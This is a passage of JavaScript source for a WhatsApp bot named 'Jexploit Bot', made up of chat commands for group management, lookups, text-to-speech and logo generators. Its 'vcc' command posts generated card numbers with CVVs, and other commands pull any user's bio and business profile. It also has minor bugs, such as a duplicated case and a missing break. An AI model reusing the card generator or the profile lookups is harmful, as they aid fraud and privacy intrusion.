🌅 Sunset: ${sunset.toLocaleTimeString()}`);

} catch (e) { reply("Unable to find that location.") }
  }
break;
case 'add2': {
                if (!m.isGroup) return m.reply(mess.group)
                if(!Access) return m.reply(mess.owner)
                if (!m.isAdmin) return reply(mess.notadmin);
                if (!m.isBotAdmin) return reply(mess.botadmin);
                let blockwwww = m.quoted ? m.quoted.sender : text.replace(/[^0-9]/g, '') + '@s.whatsapp.net'
                await conn.groupParticipantsUpdate(m.chat, [blockwwww], 'add')
         m.reply(mess.done)
}
break                 
case "disp90days": { 
 if (!m.isGroup) return reply (mess.group); 

 if (!m.isAdmin) return reply(mess.notadmin);
 if (!m.isBotAdmin) return reply(mess.botadmin);

                     await conn.groupToggleEphemeral(m.chat, 90*24*3600); 
 m.reply('Dissapearing messages successfully turned on for 90 days!'); 
 } 
 break;       
case "dispoff": { 
    if (!m.isGroup) return reply (mess.group); 

    if (!m.isAdmin) return reply(mess.notadmin);
    if (!m.isBotAdmin) return reply(mess.botadmin);
                     await conn.groupToggleEphemeral(m.chat, 0); 
 m.reply('Dissapearing messages successfully turned off!'); 
}
break;
case "disp24hours": { 
if (!m.isGroup) return reply (mess.group); 

 if (!m.isAdmin) return reply(mess.notadmin);
    if (!m.isBotAdmin) return reply(mess.botadmin);

                     await conn.groupToggleEphemeral(m.chat, 1*24*3600); 
 m.reply('Dissapearing messages successfully turned on for 24hrs!'); 
 } 
break
case "dev":
case "developer": {
  try {
    // Developer information (replace with your actual details)
    const devInfo = {
      name: "Kevin Tech",      // Developer name
      number: "256742932677",  // Developer WhatsApp number (without + or @)
      organization: "*JEXPLOIT DEVELOPMENT TEAM*",
      note: `*BOT DEVELOPER & WEBSITE DESIGNER*\n*Legally wrong, ethically right.*\n*Kelvin Tech vs everyone ☠️*`
    };

    // Create vCard
    const vcard = `BEGIN:VCARD
VERSION:3.0
FN:${devInfo.name}
ORG:${devInfo.organization};
TEL;type=CELL;type=VOICE;waid=${devInfo.number}:${devInfo.number}
NOTE:${devInfo.note}
END:VCARD`;

    // Send as contact card
    await conn.sendMessage(
      m.chat, 
      {
        contacts: {
          displayName: devInfo.name,
          contacts: [{
            displayName: devInfo.name,
            vcard: vcard
          }]
        },
        contextInfo: {
          mentionedJid: [m.sender],
          externalAdReply: {
            title: `Developer Contact`,
            body: `Contact ${devInfo.name} for support`,
            thumbnail: fs.readFileSync('./start/lib/kelvin/dev.jpg'), // Your dev photo
            mediaType: 1,
            renderLargerThumbnail: true
          }
        }
      },
      { quoted: m }
    );

    // Also send text info as fallback
    await conn.sendMessage(
      m.chat,
      { 
        text: `👨‍💻 *Developer Information*\n\n` +
              `• *Name:* ${devInfo.name}\n` +
              `• *Contact:* wa.me/${devInfo.number}\n` +
              `• *Role:* ${devInfo.note}\n` +
              `• *Team:* ${devInfo.organization}`,
              
        mentions: [m.sender]
      },
      { quoted: m }
    );

  } catch (error) {
    console.error('Error in dev command:', error);
    reply(mess.error);
  }
}
break
case "say": {
let text = args.join(" ");
    if (!text) return reply("*Text needed!*");

    try {
      const ttsData = await googleTTS.getAllAudioBase64(text, {
        lang: "en",
        slow: false,
        host: "https://translate.google.com",
        timeout: 10000,
      });

      if (!ttsData.length) return reply("*Failed to generate TTS audio.*");

      const tempFiles = [];
      for (let i = 0; i < ttsData.length; i++) {
        let filePath = `/tmp/tts_part${i}.mp3`;
        fs.writeFileSync(filePath, Buffer.from(ttsData[i].base64, "base64"));
        tempFiles.push(filePath);
      }

      
      let mergedFile = "/tmp/tts_merged.mp3";
      let ffmpegCommand = `ffmpeg -i "concat:${tempFiles.join('|')}" -acodec copy ${mergedFile}`;
      exec(ffmpegCommand, async (err) => {
        if (err) {
          console.error("FFmpeg error:", err);
          return reply("*Error merging audio files.*");
        }

        await conn.sendMessage(
          m.chat,
          {
            audio: fs.readFileSync(mergedFile),
            mimetype: "audio/mp4",
            mp3: true,
            fileName: "tts_audio.mp3",
          },
          { quoted: m }
        );

        tempFiles.forEach(file => fs.unlinkSync(file));
        fs.unlinkSync(mergedFile);
      });
    } catch (error) {
      console.error("Error in TTS Command:", error);
      reply(mess.error);
    }
}
break
case "tinylink": {
    if (!text) return reply(`*Example: ${prefix + command} https://github.com/Kevintech-hub/Jexploit-Bot*`);
    
    try {
      const response = await axios.get(`https://tinyurl.com/api-create.php?url=${text}`);
      reply(response.data);
    } catch (error) {
      console.error(error);
      reply(mess.error);
    }
}
break
case "vcc": {
const apiUrl = `${global.mess.siputzx}/api/tools/vcc-generator?type=MasterCard&count=5`;

    try {
      const response = await fetch(apiUrl);
      const result = await response.json();

      if (!result.status || !result.data || result.data.length === 0) {
        return reply("❌ Unable to generate VCCs. Please try again later.");
      }

      let responseMessage = `🎴 *Generated VCCs* (Type: Mastercard and Count: 5):\n\n`;

      result.data.forEach((card, index) => {
        responseMessage += `#️⃣ *Card ${index + 1}:*\n`;
        responseMessage += `🔢 *Card Number:* ${card.cardNumber}\n`;
        responseMessage += `📅 *Expiration Date:* ${card.expirationDate}\n`;
        responseMessage += `🧾 *Cardholder Name:* ${card.cardholderName}\n`;
        responseMessage += `🔒 *CVV:* ${card.cvv}\n\n`;
      });

      reply(responseMessage);
    } catch (error) {
      console.error("Error fetching VCC data:", error);
      reply(mess.error);
    }
}
break
case 'calculate':
case 'calc':
case 'math': {
    if (!q) {
        reply('Send an expression after the command.\nExample: .calculate (12 + 8) * 3 / 2')
        break
    }
    try {
        // let people type 5x5 or 5÷5 as well as 5*5 and 5/5
        const expression = q.replace(/x/gi, '*').replace(/÷/g, '/')
        const result = evaluate(expression)
        reply(`🧮 *${q}* = *${result}*`)
    } catch (err) {
        reply("That's not a valid expression. Example: .calculate 25 * 4 - 10")
    }
    
}
break
case "owner": {
    try {
        
        // Get owner info from SQLite
        const ownernumber = await db.get(botNumber, 'ownernumber', '256742932677');
        const ownername = await db.get(botNumber, 'ownername', 'Owner');
        
        // Format the number
        const cleanNumber = String(ownernumber).replace(/\D/g, '');
        
        // Create contact vcard
        const ownerContact = [{
            displayName: ownername,
            vcard: `BEGIN:VCARD\nVERSION:3.0\nN:${ownername}\nFN:${ownername}\nitem1.TEL;waid=${cleanNumber}:${cleanNumber}\nitem1.X-ABLabel:Mobile\nEND:VCARD`,
        }];

        // Send only the contact
        await conn.sendMessage(
            m.chat,
            { 
                contacts: { 
                    displayName: `Owner Contact`, 
                    contacts: ownerContact 
                }
            },
            { quoted: m }
        );
        
    } catch (error) {
        console.error('Error sending owner contact:', error.message);
        reply(mess.error);
    }
    
}
break
case 'listpc': {
    if (!Access) return reply(mess.owner)
    const allChats = store.chats ? Object.values(store.chats.all()) : []
    const privateChats = allChats.filter(chat => chat.id?.endsWith('@s.whatsapp.net'))

    if (!privateChats.length) {
        reply('No private chats found.')
        break
    }

    let text = `📋 *Private Chats (${privateChats.length})*\n\n`
    privateChats.forEach((chat, i) => {
        const number = chat.id.split('@')[0]
        const contact = store.contacts?.[chat.id]
        const name = contact?.name || contact?.notify || contact?.verifiedName || 'Unknown'
        text += `${i + 1}. ${name} — ${number}\n`
    })

    reply(text)
    
}
break
case 'getbisnis':
case 'getbusiness': {
    try {
        let input = m.quoted ? m.quoted.sender : text || m.sender;
        
        if (!input) {
            return reply(`⚠️ Please provide a phone number or reply to a message!\n\nUsage: *${prefix}getbusiness 256742932677*`);
        }
        
        // Clean and format the number
        input = input.replace(/[^0-9]/g, '');
        
        let target;
        if (input.startsWith('0')) {
            target = '256' + input.slice(1) + '@s.whatsapp.net';
        } else if (input.length === 9) {
            target = '256' + input + '@s.whatsapp.net';
        } else if (input.length === 12 && input.startsWith('256')) {
            target = input + '@s.whatsapp.net';
        } else {
            target = input + '@s.whatsapp.net';
        }
        
        // Get business profile
        const profile = await conn.getBusinessProfile(target);
        
        // Check if profile exists
        if (!profile) {
            return reply(`❌ No business profile found for this number.`);
        }
        
        // Get name and profile picture
        const name = await conn.getName(target).catch(() => 'Unknown');
        const pfp = await conn.profilePictureUrl(target, 'image').catch(() => null);
        
        // Safely extract profile data
        const desc = profile?.description || 'No description available';
        const category = profile?.category || 'Not specified';
        const website = profile?.website || 'Not provided';
        const address = profile?.address || 'Not provided';
        const email = profile?.email || 'Not provided';
        
        const caption = `📇 *BUSINESS PROFILE*\n\n` +
            `👤 *Name:* ${name}\n` +
            `🏢 *Category:* ${category}\n` +
            `🌐 *Website:* ${website}\n` +
            `📍 *Address:* ${address}\n` +
            `✉️ *Email:* ${email}\n\n` +
            `📝 *Description:*\n${desc}`;
        
        if (pfp) {
            await conn.sendMessage(m.chat, {
                image: { url: pfp },
                caption: caption
            }, { quoted: m });
        } else {
            await reply(caption);
        }
        
    } catch (err) {
        console.error('GetBusiness error:', err);
        
        if (err.message.includes('404')) {
            reply(`❌ Business profile not found for this number.`);
        } else {
            reply(`❌ Failed to fetch business profile: ${err.message}`);
        }
    }
    
}
break
case "botstatus":
case "stats": {
    const used = process.memoryUsage();
    const totalRam = os.totalmem();
    const freeRam = os.freemem();
    const usedRam = totalRam - freeRam;
    const ramPercent = ((usedRam / totalRam) * 100).toFixed(1);
    
    const disk = await checkDiskSpace(process.cwd());
    const diskUsed = disk.size - disk.free;
    const diskPercent = ((diskUsed / disk.size) * 100).toFixed(1);
    
    const latencyStart = performance.now();
    await reply("⏳ *Calculating System Info...*");
    const latencyEnd = performance.now();
    const ping = `${(latencyEnd - latencyStart).toFixed(2)} ms`;
    
    const botUptime = runtime(require('./lib/uptime').seconds());
    const serverUptime = getServerUptime();
    
    const response = `
╭──❖ 「 BOT STATUS 」 ❖──
│
🔸 *Ping*       : ${ping}
🔸 *Bot Uptime* : ${botUptime}
🔸 *Server Uptime* : ${serverUptime}
│
🔹 *RAM*        : ${formatSize(usedRam)} / ${formatSize(totalRam)} (${ramPercent}%)
🔹 *Heap*       : ${formatSize(used.heapUsed)} / ${formatSize(used.heapTotal)}
│
🔸 *Disk*       : ${formatSize(diskUsed)} / ${formatSize(disk.size)} (${diskPercent}%)
🔸 *Free Disk*  : ${formatSize(disk.free)}
│
🔹 *Platform*   : ${detectPlatform()}
🔹 *Node*       : ${process.version}
🔹 *CPU*        : ${os.cpus()[0].model.substring(0, 25)}...
│
╰────────────────────❖`;

    await conn.sendMessage(m.chat, { text: response.trim() }, { quoted: m });
    break;
}
case "getabout": {
    if (!Access) return reply(mess.owner);
    
    let userId;
    
    // Check if replying to a message or providing a number
    if (m.quoted) {
        userId = m.quoted.sender;
    } else if (text) {
        // Format the number if provided
        let cleanNumber = text.replace(/[^0-9]/g, '');
        if (cleanNumber.startsWith('0')) {
            cleanNumber = '256' + cleanNumber.slice(1);
        }
        userId = cleanNumber + '@s.whatsapp.net';
    } else {
        return reply('⚠️ Reply to a user or provide a phone number!\n\nUsage:\n• Reply to a message: *.getabout*\n• Provide number: *.getabout 256742932677*');
    }

    try {
        // Fetch user's status/about
        const { status, setAt } = await conn.fetchStatus(userId);
        
        if (!status) {
            return reply(`❌ No about/bio found for @${userId.split('@')[0]}`, { mentions: [userId] });
        }
        
        const formattedDate = moment(setAt).format("MMMM Do YYYY, h:mm:ss A");
        
        await conn.sendMessage(m.chat, { 
            text: `📝 *ABOUT/BIO*\n\n👤 *User:* @${userId.split('@')[0]}\n📋 *Status:* "${status}"\n\n🕒 *Set at:* ${formattedDate}`,
            mentions: [userId] 
        }, { quoted: m });

    } catch (error) {
        console.error('Getabout error:', error);
        
        if (error.message.includes('404')) {
            reply(`❌ No about/bio found for this user.`);
        } else {
            reply(`❌ Failed to fetch about: ${error.message}`);
        }
    }
    
}
break
case "smartphone":
case "gsmarena": {
    if (!text) return reply("*Please provide a query to search for smartphones.*");

    try {
      let result;
      let success = false;
      
      // Try primary API first
      try {
        const apiUrl = `${global.mess.siputzx}/api/s/gsmarena?query=${encodeURIComponent(text)}`;
        const response = await fetch(apiUrl);
        result = await response.json();

        if (result.status && result.data && result.data.length > 0) {
          success = true;
        } else {
          throw new Error('Primary API returned no results');
        }
      } catch (primaryError) {
        console.log('Primary API failed, trying fallback API...');
        
        // Fallback to new API
        const fallbackUrl = `https://api.nexray.eu.cc/search/gsmarena?q=${encodeURIComponent(text)}`;
        const fallbackResponse = await fetch(fallbackUrl);
        const fallbackResult = await fallbackResponse.json();
        
        if (fallbackResult.status && fallbackResult.result && fallbackResult.result.length > 0) {
          result = { status: true, data: fallbackResult.result };
          success = true;
        } else {
          throw new Error('Fallback API also failed');
        }
      }

      if (!success || !result.data || result.data.length === 0) {
        return reply("*No results found. Please try another query.*");
      }

      const limitedResults = result.data.slice(0, 10);
      let responseMessage = `*Top 10 Results for "${text}":*\n\n`;

      for (let item of limitedResults) {
        responseMessage += `📱 *Name:* ${item.name}\n`;
        responseMessage += `📝 *Description:* ${item.description}\n`;
        responseMessage += `🌐 [View Image](${item.thumbnail})\n\n`;
      }

      reply(responseMessage);
    } catch (error) {
      console.error('Error fetching results from GSMArena API:', error);
      reply(mess.error);
    }
}
break
case "countryinfo": {
const country = args.join(' ');
    
    if (!country) return reply("*Please provide a country name. Example: `.countryinfo Uganda*`");
    
    try {
      const response = await fetch(`${global.mess.siputzx}/api/tools/countryInfo?name=${encodeURIComponent(country)}`);
      const data = await response.json();
      
      if (!data.status || !data.data) {
        return reply(`No information found for "${country}"`);
      }
      
      const info = data.data;
      
      let message = `*Country Information: ${info.name}*\n\n`;
      message += `Capital: ${info.capital || 'N/A'}\n`;
      message += `Phone Code: ${info.phoneCode || 'N/A'}\n`;
      message += `Continent: ${info.continent?.name || 'N/A'}\n`;
      message += `Coordinates: ${info.coordinates?.latitude || 'N/A'}, ${info.coordinates?.longitude || 'N/A'}\n`;
      message += `Area: ${info.area?.squareKilometers?.toLocaleString() || 'N/A'} km²\n`;
      message += `Landlocked: ${info.landlocked ? 'Yes' : 'No'}\n`;
      message += `Famous For: ${info.famousFor || 'N/A'}\n`;
      message += `Government: ${info.constitutionalForm || 'N/A'}\n`;
      message += `Currency: ${info.currency || 'N/A'}\n`;
      message += `Driving Side: ${info.drivingSide || 'N/A'}\n`;
      message += `Internet TLD: ${info.internetTLD || 'N/A'}\n`;
      message += `ISO Code: ${info.isoCode?.alpha2?.toUpperCase() || 'N/A'}\n\n`;
      
      if (info.languages) {
        message += `Languages:\n`;
        if (info.languages.native?.length) message += `  Native: ${info.languages.native.join(', ')}\n`;
        if (info.languages.codes?.length) message += `  Codes: ${info.languages.codes.join(', ')}\n`;
      }
      
      if (info.neighbors?.length) {
        message += `\nNeighboring Countries:\n`;
        info.neighbors.slice(0, 3).forEach(neighbor => {
          message += `  • ${neighbor.name}\n`;
        });
      }
      
      if (info.flag) {
        await conn.sendMessage(m.chat, {
          image: { url: info.flag },
          caption: message
        }, { quoted: m });
      } else {
        reply(message);
      }
      
    } catch (error) {
      console.error('Country info error:', error);
      reply("Error fetching country information.");
    }
}
break
case "time": {
    try {
        const now = moment().tz(global.timezones || "Africa/Kampala");
        const timeInfo = `
⏰ *Current Bot Time* ⏰

🌍 *Timezone:* ${now.format('z (Z)')}
📅 *Date:* ${now.format('dddd, MMMM Do YYYY')}
🕒 *Time:* ${now.format('h:mm:ss A')}
🕛 *24-hour format:* ${now.format('HH:mm:ss')}
📆 *Week Number:* ${now.format('WW')}
⏳ *Day of Year:* ${now.format('DDD')}

> ${global.wm || 'Jexploit Bot'}
        `.trim();

        await conn.sendMessage(m.chat, { text: timeInfo }, { quoted: m });

    } catch (error) {
        console.error('Error in time command:', error);
        reply('❌ *Unable to fetch time information.*');
    }
    
}
// ===== EOHOT EFFECTS ============
break
case "glossysilver": {
    try {
        if (!text) return reply('Please provide text. Example: .glossysilver Hello World');
        
        let query = text.trim();
        let res = await fetch(`https://api.giftedtech.co.ke/api/photooxy/glossy-silver?apikey=gifted&text=${encodeURIComponent(query)}`);
        
        if (!res.ok) {
            throw new Error(`API request failed with status ${res.status}`);
        }
        
        let json = await res.json();
        
        // Check if the response has the expected structure
        if (json && json.success && json.result && json.result.image_url) {
            await conn.sendMessage(m.chat, { 
                image: { url: json.result.image_url },
                caption: `✨ Glossy Silver Text: ${query}`
            }, { quoted: m });
        } else {
            throw new Error('Invalid API response structure');
        }
    } catch (error) {
        console.error('Error generating glossy silver text:', error);
        reply(mess.error);
    }
}
break
case 'arting': {
    if (!text) return reply('Provide text! Example: .arting girl wearing glasses');
    await conn.sendMessage(m.chat, { react: { text: '✨', key: m.key }});
    
    try {
        await conn.sendMessage(m.chat, { image: { url: `https://api.nekorinn.my.id/ai-img/arting?text=${text}` }, caption: `> ${global.wm}`}, { quoted: m });
    } catch (err) {
        console.log(err.message);
        conn.sendMessage(m.chat, { react: { text: '❌', key: m.key }});
        reply(mess.error);
    }
}  
break   
case "advancedglow": {
let q = args.join(" ");
    if (!q) {
      return reply(`*Example: ${prefix}advancedglow Kevin*`);
    }

    const link = "https://en.ephoto360.com/advanced-glow-effects-74.html";

    try {
      let result = await ephoto(link, q);
      await conn.sendMessage(
        m.chat,
        { image: { url: result }, caption: `> ${global.wm}` },
        { quoted: m }
      );
    } catch (error) {
      console.error("Error in advancedglow command:", error);
      reply(mess.error);
      }
}
break
case "blackpinklogo": {
    let q = args.join(" ");
    if (!q) {
      return reply(`*Example: ${prefix}blackpinklogo Kevin*`);
    }

    const link = "https://en.ephoto360.com/create-blackpink-logo-online-free-607.html";

    try {
      let result = await ephoto(link, q);
      await conn.sendMessage(
        m.chat,
        { image: { url: result }, caption: `> ${global.wm}` },
        { quoted: m }
      );
    } catch (error) {
      console.error("Error in blackpinklogo command:", error);
      reply("*An error occurred while generating the effect.*");
    }
}
break
case "blackpinkstyle": {
    let q = args.join(" ");
    if (!q) {
      return reply(`*Example: ${prefix}blackpinkstyle Kevin*`);
    }

    const link = "https://en.ephoto360.com/online-blackpink-style-logo-maker-effect-711.html";

    try {
      let result = await ephoto(link, q);
      await conn.sendMessage(
        m.chat,
        { image: { url: result }, caption: `> ${global.wm}` },
        { quoted: m }
      );
    } catch (error) {
      console.error("Error in blackpinkstyle command:", error);
      reply("*An error occurred while generating the effect.*");
    }
}
break
case "cartoonstyle": {
    let q = args.join(" ");
    if (!q) {
      return reply(`*Example: ${prefix}cartoonstyle Kevin*`);
    }

    const link = "https://en.ephoto360.com/create-a-cartoon-style-graffiti-text-effect-online-668.html";

    try {
      let result = await ephoto(link, q);
      await conn.sendMessage(
        m.chat,
        { image: { url: result }, caption: `> ${global.wm}` },
        { quoted: m }
      );
    } catch (error) {
      console.error("Error in cartoonstyle command:", error);
      reply("*An error occurred while generating the effect.*");
    }
}
break
case "deadpool": {
    let q = args.join(" ");
    if (!q) {
      return reply(`*Example: ${prefix}deadpool Kevin*`);
    }

    const link = "https://en.ephoto360.com/create-light-effects-green-neon-online-429.html";

    try {
      let result = await ephoto(link, q);
      await conn.sendMessage(
        m.chat,
        { image: { url: result }, caption: `> ${global.wm}` },
        { quoted: m }
      );
    } catch (error) {
      console.error("Error in deadpool command:", error);
      reply("*An error occurred while generating the effect.*");
    }
} 
break
case "effectclounds": {
let q = args.join(" ");
    if (!q) {
      return reply(`*Example: ${prefix}effectclouds Kevin*`);
    }

    const link = "https://en.ephoto360.com/write-text-effect-clouds-in-the-sky-online-619.html";

    try {
      let result = await ephoto(link, q);
      await conn.sendMessage(
        m.chat,
        { image: { url: result }, caption: `> ${global.wm}` },
        { quoted: m }
      );
    } catch (error) {
      console.error("Error in effectclouds command:", error);
      reply("*An error occurred while generating the effect.*");
    }
}
break
case "flagtext": {
let q = args.join(" ");
    if (!q) {
      return reply(`*Example: ${prefix}flagtext Kevin*`);
    }

    const link = "https://en.ephoto360.com/nigeria-3d-flag-text-effect-online-free-753.html";

    try {
      let result = await ephoto(link, q);
      await conn.sendMessage(
        m.chat,
        { image: { url: result }, caption: `> ${global.wm}` },
        { quoted: m }
      );
    } catch (error) {
      console.error("Error in flagtext command:", error);
      reply("*An error occurred while generating the effect.*");
    }
}
break
case "freecreate": {
    let q = args.join(" ");
    if (!q) {
      return reply(`*Example: ${prefix}freecreate Kevin*`);
    }

    const link = "https://en.ephoto360.com/free-create-a-3d-hologram-text-effect-441.html";

    try {
      let result = await ephoto(link, q);
      await conn.sendMessage(
        m.chat,
        { image: { url: result }, caption: `> ${global.wm}` },
        { quoted: m }
      );
    } catch (error) {
      console.error("Error in freecreate command:", error);
      reply("*An error occurred while generating the effect.*");
    }
}
break
case "galaxystyle": {
    let q = args.join(" ");
    if (!q) {
      return reply(`*Example: ${prefix}galaxystyle Kevin*`);
    }

    const link = "https://en.ephoto360.com/create-galaxy-style-free-name-logo-438.html";

    try {
      let result = await ephoto(link, q);
      await conn.sendMessage(
        m.chat,
        { image: { url: result }, caption: `> ${global.wm}` },
        { quoted: m }
      );
    } catch (error) {
      console.error("Error in galaxystyle command:", error);
      reply("*An error occurred while generating the effect.*");
    }
}
break
case "galaxywallpaper": {
    let q = args.join(" ");
    if (!q) {
      return reply(`*Example: ${prefix}galaxywallpaper Kevin*`);
    }

    const link = "https://en.ephoto360.com/create-galaxy-wallpaper-mobile-online-528.html";

    try {
      let result = await ephoto(link, q);
      await conn.sendMessage(
        m.chat,
        { image: { url: result }, caption: `> ${global.wm}` },
        { quoted: m }
      );
    } catch (error) {
      console.error("Error in galaxywallpaper command:", error);
      reply("*An error occurred while generating the effect.*");
    }
}
break
case "makingneon": {
    let q = args.join(" ");
    if (!q) {
      return reply(`*Example: ${prefix}makingneon Kevin*`);
    }

    const link = "https://en.ephoto360.com/making-neon-light-text-effect-with-galaxy-style-521.html";

    try {
      let result = await ephoto(link, q);
      await conn.sendMessage(
        m.chat,
        { image: { url: result }, caption: `> ${global.wm}` },
        { quoted: m }
      );
    } catch (error) {
      console.error("Error in makingneon command:", error);
      reply("*An error occurred while generating the effect.*");
    }
}
case "matrix": {
    let q = args.join(" ");
    if (!q) {
      return reply(`*Example: ${prefix}matrix Kevin*`);
    }

    const link = "https://en.ephoto360.com/matrix-text-effect-154.html";

    try {
      let result = await ephoto(link, q);
      await conn.sendMessage(
        m.chat,
        { image: { url: result }, caption: `> ${global.wm}` },
        { quoted: m }
      );
    } catch (error) {
      console.error("Error in matrix command:", error);
      reply("*An error occurred while generating the effect.*");
    }
}
break
case"royaltext": {
let q = args.join(" ");
    if (!q) {
      return reply(`*Example: ${prefix}royaltext Kevin*`);
    }

    const link = "https://en.ephoto360.com/royal-text-effect-online-free-471.html";

    try {
      let result = await ephoto(link, q);
      await conn.sendMessage(
        m.chat,
        { image: { url: result }, caption: `> ${global.wm}` },
        { quoted: m }
      );
    } catch (error) {
      console.error("Error in royaltext command:", error);
      reply("*An error occurred while generating the effect.*");
    }
}
break
case "sand": {
    let q = args.join(" ");
    if (!q) {
      return reply(`*Example: ${prefix}sand Kevin*`);
    }

    const link = "https://en.ephoto360.com/write-in-sand-summer-beach-online-576.html";

    try {
      let result = await ephoto(link, q);
      await conn.sendMessage(
        m.chat,
        { image: { url: result }, caption: `> ${global.wm}` },
        { quoted: m }
      );
    } catch (error) {
      console.error("Error in sand command:", error);
      reply("*An error occurred while generating the effect.*");
    }
}
break
case "summerbeach": {
    let q = args.join(" ");
    if (!q) {
      return reply(`*Example: ${prefix}summerbeach Kevin*`);
    }

    const link = "https://en.ephoto360.com/write-in-sand-summer-beach-online-free-595.html";

    try {
      let result = await ephoto(link, q);
      await conn.sendMessage(
        m.chat,
        { image: { url: result }, caption: `> ${global.wm}` },
        { quoted: m }
      );
    } catch (error) {
      console.error("Error in summerbeach command:", error);
      reply("*An error occurred while generating the effect.*");
    }
}
break
case "typography": {
    let q = args.join(" ");
    if (!q) {
      return reply(`*Example: ${prefix}typography Kevin*`);
    }

    const link = "https://en.ephoto360.com/create-typography-text-effect-on-pavement-online-774.html";

    try {
      let result = await ephoto(link, q);
      await conn.sendMessage(
        m.chat,
        { image: { url: result }, caption: `> ${global.wm}` },
        { quoted: m }
      );
    } catch (error) {
      console.error("Error in typography command:", error);
      reply("*An error occurred while generating the effect.*");
    }
}
break
case "luxurygold": {
let q = args.join(" ");
    if (!q) {
      return reply(`*Example: ${prefix}luxurygold Kevin*`);
    }

    const link = "https://en.ephoto360.com/create-a-luxury-gold-text-effect-online-594.html";

    try {
      let result = await ephoto(link, q);
      await conn.sendMessage(
        m.chat,
        { image: { url: result }, caption: `> ${global.wm}` },
        { quoted: m }
      );
    } catch (error) {
      console.error("Error in luxurygold command:", error);
      reply("*An error occurred while generating the effect.*");
    }
}
break
case "glossysilver": {
const text = args.join(" ");
        if (!text) return reply(`*Example: ${prefix}glossysilver Kevin*`);
        
        try {
            await reply("✨ Creating glossy silver text effect... Please wait ⏳");
            
            const axios = require('axios');
            const apiUrl = `https://api.princetechn.com/api/ephoto360/glossysilver?apikey=prince&text=${encodeURIComponent(text)}`;
            
            const response = await axios.get(apiUrl);
            
            if (response.data && response.data.success && response.data.result && response.data.result.image_url) {
                await conn.sendMessage(m.chat, {
                    image: { url: response.data.result.image_url },
                    caption: `> ${global.wm}`
                }, { quoted: m });
            } else {
                reply("Failed to generate glossy silver text. Please try again.");
            }
        } catch (error) {
            console.error("Error in glossysilver command:", error);
            reply("Error generating glossy silver text. Please try again later.");
        }
}
break
case "bear":
case "bearlogo":
case "beartext": {
  if (!text) return reply(`*Example: ${prefix}firetext Kevin*`);

    try {
        await reply(`🐻 *Creating bear logo for:* ${q}\n⏳ Please wait...`);
        
        const apiUrl = `https://api.nexray.eu.cc/textpro/bear?text=${encodeURIComponent(text)}`;
        
        const response = await axios.get(apiUrl, {
            responseType: 'arraybuffer',
            timeout: 20000
        });

        await conn.sendMessage(m.chat, {
            image: Buffer.from(response.data),
            caption: `> ${global.wm}`
        }, { quoted: m });
        
        await conn.sendMessage(m.chat, { react: { text: "✅", key: m.key } });

    } catch (error) {
        console.error("Error in bear command:", error);
        reply("*❌ An error occurred while generating the bear logo.*\nPlease try again later.");
    }
    
}
break
case "comic":
case "comiclogo":
case "comictext": {
    if (!text) return reply(`*🎭 COMIC LOGO MAKER*\n\n*Example:* ${prefix}comic Kevin\n*Example:* ${prefix}comiclogo Jexploit`);

    try {
        await reply(`🎭 *Creating comic logo for:* ${text}\n⏳ Please wait...`);
        
        const apiUrl = `https://api.nexray.eu.cc/textpro/comic?text=${encodeURIComponent(text)}`;
        
        const response = await axios.get(apiUrl, {
            responseType: 'arraybuffer',
            timeout: 20000
        });

        await conn.sendMessage(m.chat, {
            image: Buffer.from(response.data),
            caption: `> ${global.wm}`
        }, { quoted: m });
        
        await conn.sendMessage(m.chat, { react: { text: "✅", key: m.key } });

    } catch (error) {
        console.error("Error in comic command:", error);
        reply("*❌ An error occurred while generating the comic logo.*\nPlease try again later.");
    }
    break;
}

case "devilwings":
case "devil":
case "devilwingstext": {
    if (!text) return reply(`*👿 DEVIL WINGS LOGO MAKER*\n\n*Example:* ${prefix}devilwings Kevin\n*Example:* ${prefix}devil Jexploit`);

    try {
        await reply(`👿 *Creating devil wings logo for:* ${text}\n⏳ Please wait...`);
        
        const apiUrl = `https://api.nexray.eu.cc/textpro/devil-wings?text=${encodeURIComponent(text)}`;
        
        const response = await axios.get(apiUrl, {
            responseType: 'arraybuffer',
            timeout: 20000
        });

        await conn.sendMessage(m.chat, {
            image: Buffer.from(response.data),
            caption: `> ${global.wm}`
        }, { quoted: m });
        
        await conn.sendMessage(m.chat, { react: { text: "✅", key: m.key } });

    } catch (error) {
        console.error("Error in devilwings command:", error);
        reply("*❌ An error occurred while generating the devil wings logo.*\nPlease try again later.");
    }
    break;
}

case "wolfgalaxy":
case "wolf":
case "wolfgalaxytext": {
    if (!text) return reply(`*🐺 WOLF GALAXY LOGO MAKER*\n\n*Usage:* ${prefix}wolfgalaxy Lance|Kev\n*Example:* ${prefix}wolfgalaxy Kevin|Tech\n\n_Use | to separate first and second text_`);

    // Split text by | for two text inputs
    const texts = text.split('|');
    const text1 = texts[0]?.trim() || '';
    const text2 = texts[1]?.trim() || text1;

    if (!text1) {
        return reply(`*🐺 WOLF GALAXY LOGO MAKER*\n\n*Usage:* ${prefix}wolfgalaxy Lance|Kev\n*Example:* ${prefix}wolfgalaxy Kevin|Tech`);
    }

    try {
        await reply(`🐺 *Creating wolf galaxy logo for:* ${text1} & ${text2}\n⏳ Please wait...`);
        
        const apiUrl = `https://api.nexray.eu.cc/textpro/wolf-galaxy?text1=${encodeURIComponent(text1)}&text2=${encodeURIComponent(text2)}`;
        
        const response = await axios.get(apiUrl, {
            responseType: 'arraybuffer',
            timeout: 20000
        });

        await conn.sendMessage(m.chat, {
            image: Buffer.from(response.data),
            caption: `> ${global.wm}`
        }, { quoted: m });
        
        await conn.sendMessage(m.chat, { react: { text: "✅", key: m.key } });

    } catch (error) {
        console.error("Error in wolfgalaxy command:", error);
        reply("*❌ An error occurred while generating the wolf galaxy logo.*\nPlease try again later.");
    }
    
}
break
case 'firetext':
case 'fire':
case 'firetxt': {
    if (!text) return reply(`*Example: ${prefix}firetext Kevin*`);

    try {
        const apiUrl = `${global.wow}ephoto360/fireText?apikey=${global.KevinApi}&text=${encodeURIComponent(text)}`;
        const response = await axios.get(apiUrl);

        // ✅ Updated response handling
        if (response.data?.status === true && response.data?.data?.image_url) {
            await conn.sendMessage(m.chat, {
                image: { url: response.data.data.image_url },
                caption: `> ${global.wm}`
            }, { quoted: m });
        } else {
            reply(`Failed to generate fire text.`);
        }
    } catch (error) {
        console.error('Fire text error:', error.message);
        reply(`Error: ${error.message}`);
    }
}
break
case 'neontext':
case 'neon':
case 'neontxt': {
    const text = args.join(" ");
    if (!text) return reply(`*Example: ${prefix}neontext Kelvin*`);

    try {
        const apiUrl = `${global.wow}ephoto360/neonText?apikey=${global.KevinApi}&text=${encodeURIComponent(text)}`;
        const response = await axios.get(apiUrl);

